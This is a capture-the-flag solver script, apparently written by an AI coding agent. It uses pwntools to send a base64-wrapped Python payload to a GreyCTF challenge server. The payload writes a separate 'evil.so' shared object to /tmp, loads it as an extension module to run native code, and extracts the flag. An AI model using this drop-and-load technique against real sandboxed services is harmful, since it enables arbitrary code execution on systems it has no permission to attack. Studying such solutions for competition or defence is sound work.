#!/usr/bin/env python3
import base64
import os
import re
import sys
import argparse
from pathlib import Path

from pwn import context, remote


HOST = "challs.nusgreyhats.org"
PORT = 31467


HERE = Path(__file__).resolve().parent
SO_B64 = base64.b64encode((HERE / "evil.so").read_bytes()).decode()


PAYLOAD_TEMPLATE = r'''
import base64
import importlib.machinery
import importlib.util

NONCE = "{nonce}"
SO_B64 = "{so_b64}"
path = "/tmp/grey.so"
open(path, "wb").write(base64.b64decode(SO_B64))
loader = importlib.machinery.ExtensionFileLoader("grey", path)
spec = importlib.util.spec_from_file_location("grey", path, loader=loader)
try:
    mod = importlib.util.module_from_spec(spec)
    loader.exec_module(mod)
except Exception as e:
    print("IMPORT_ERROR=" + type(e).__name__ + ":" + str(e))
print("NONCE=" + NONCE)
'''


def run(host: str, port: int, nonce: str) -> str:
    context.log_level = "error"
    payload = PAYLOAD_TEMPLATE.format(nonce=nonce, so_b64=SO_B64).encode()
    blob = base64.b64encode(payload)

    io = remote(host, port, timeout=20)
    io.recvuntil(b"enter size of exploit script > ")
    io.sendline(str(len(blob)).encode())
    io.recvuntil(b"enter exploit script (base64-encoded) > ")
    io.send(blob)
    out = io.recvall(timeout=20).decode("latin-1", errors="replace")
    io.close()
    return out


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default=HOST)
    ap.add_argument("--port", type=int, default=PORT)
    ap.add_argument("--nonce", default="codex-" + os.urandom(8).hex())
    args = ap.parse_args()

    out = run(args.host, args.port, args.nonce)
    sys.stdout.write(out)
    if args.nonce not in out:
        print("missing nonce", file=sys.stderr)
        return 2
    m = re.search(r"grey\{[^}\n\r]*\}", out)
    if not m:
        print("missing flag", file=sys.stderr)
        return 3
    print("EXTRACTED_FLAG=" + m.group(0))
    print("EXTRACTED_LEN=" + str(len(m.group(0))))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
